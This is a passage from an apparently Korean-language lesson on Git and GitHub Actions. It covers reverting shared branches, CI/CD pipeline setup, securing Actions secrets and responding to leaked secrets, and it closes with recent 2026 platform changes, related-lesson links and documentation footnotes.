그다음 `git revert`로 `main`을 맞춘다.[^grevert] `reset`과 force push는 역사를 고쳐 다른 사람의 저장소와 어긋나므로 함께 쓰는 branch에서는 쓰지 않는다. 원인은 `git bisect`나 로그로 찾아 새 PR로 고친다.

## CI/CD pipeline을 어떻게 구성했나요?

PR에서는 lint와 test만 돌리고, 통과해야 merge할 수 있게 required check로 건다. `main`에 합쳐지면 Image를 만들어 commit SHA로 tag하고 Registry에 올린 뒤 배포한다. test한 Image를 그대로 배포하는 것이 핵심이다.

배포가 겹치지 않게 `concurrency`로 묶고, 운영 배포는 `environment`로 승인과 secret을 나눈다. 시간은 cache와 job 나누기로 줄인다.

## GitHub Actions에서 secret을 어떻게 지키나요?

cloud 자격 증명은 OIDC로 바꿔 오래가는 key를 없앤다. 남는 secret은 environment에 두고 승인을 건다. `GITHUB_TOKEN`은 `permissions`로 읽기만 준다.

외부 코드가 권한을 쥐지 못하게 한다. action은 commit SHA나 lockfile로 고정하고, fork PR은 secret이 없는 `pull_request`로 검사한다. PR 제목 같은 값은 환경 변수로 넘겨 script injection을 막는다.[^secure]

## 실수로 secret을 push했습니다. 무엇부터 하나요?

**폐기하고 새로 발급하는 것이 먼저**다. commit을 지우는 것이 아니다. 역사를 고쳐도 fork, 남의 clone, bot이 이미 가져간 것은 되돌릴 수 없다.[^sensitive]

접근 로그로 쓰인 흔적을 확인하고 팀에 알린다. 다시 일어나지 않게 push protection과 pre-commit 검사를 켠다.

# 최신 동향

- **workflow lockfile**: 2026년 10월에 정식 기능이 됐다. `gh actions-lock`이 action과 그 안의 action까지 commit으로 고정한 `actions.lock`을 만든다.[^cl-lock] 문서도 SHA pinning보다 먼저 권한다.
- **`pull_request_target`이 기본으로 막힌다**: 2026년 12월 2일부터 공개 저장소에서 따로 허용해야 돈다.[^cl-prt] `actions/checkout` v7도 이 event에서 fork 코드 checkout을 거절한다.[^checkout] 6월부터는 믿을 수 없는 event에 default branch의 cache를 읽기 전용으로만 준다.[^cl-cache]
- **step 동시 실행과 배포 queue**: 한 job 안에서 `parallel`과 `background`로 step을 함께 돌릴 수 있다(2026년 6월).[^cl-par] `concurrency`의 `queue: max`는 100개까지 차례로 기다리게 한다(2026년 5월).[^cl-queue]
- **Node 20 action이 돌지 않는다**: 2026년 9월부터 runner는 Node 24만 쓴다.[^cl-node] 오래된 `actions/checkout@v3` 같은 것을 쓴다면 올려야 한다.

# 이어지는 레슨

## 먼저

- [Docker](docker.md): workflow가 만들어 배포하는 Image가 무엇인지

## 다음

- [의존성 보안](../concepts/dependency-security.md): Dependabot과 lockfile로 공급망을 지키는 방법
- [Flyway](flyway.md): 배포와 함께 DB schema를 바꾸는 방법
- [JUnit과 Mockito](junit-mockito.md): CI에서 돌릴 test를 쓰는 방법
- [Google Cloud](google-cloud.md): OIDC로 배포할 cloud 쪽 준비
- [Vitest와 Testing Library](vitest-testing-library.md): CI에서 돌릴 프론트엔드 테스트

[^gbranch]: Pro Git: Branches in a Nutshell
[^prebase]: Pro Git: Rebasing
[^grevert]: Git: git-revert
[^ggc]: Git: git-gc
[^gmerge]: Git: git-merge
[^gignore]: Git: gitignore
[^gbisect]: Git: git-bisect
[^githome]: Git: 공식 사이트
[^flow]: GitHub Docs: GitHub flow
[^prmerge]: GitHub Docs: Pull request merges
[^rules]: GitHub Docs: About rulesets
[^sensitive]: GitHub Docs: Removing sensitive data from a repository
[^pushprot]: GitHub Docs: Push protection
[^syntax]: GitHub Docs: Workflow syntax
[^events]: GitHub Docs: Events that trigger workflows
[^runners]: GitHub Docs: GitHub-hosted runners
[^cache]: GitHub Docs: Dependency caching
[^retention]: GitHub Docs: Actions retention period
[^secrets]: GitHub Docs: Secrets
[^envs]: GitHub Docs: Deployments and environments
[^token]: GitHub Docs: GITHUB_TOKEN
[^oidc]: GitHub Docs: OpenID Connect
[^reuse]: GitHub Docs: Reuse workflows
[^secure]: GitHub Docs: Secure use reference
[^prt]: GitHub Docs: Securely using pull_request_target
[^lock]: GitHub Docs: Workflow dependency lockfiles
[^debug]: GitHub Docs: Enable debug logging
[^limits]: GitHub Docs: Actions limits
[^billing]: GitHub Docs: GitHub Actions billing
[^rates]: GitHub Docs: Actions runner pricing
[^checkout]: actions/checkout README
[^cl-prt]: GitHub Changelog 2026-12-02: pull_request_target 기본 차단
[^cl-lock]: GitHub Changelog 2026-10-28: workflow lockfiles GA
[^cl-cache]: GitHub Changelog 2026-06-26: read-only cache
[^cl-par]: GitHub Changelog 2026-06-25: parallel steps
[^cl-queue]: GitHub Changelog 2026-05-07: concurrency queue
[^cl-node]: GitHub Changelog 2026-09-23: Node 20 제거
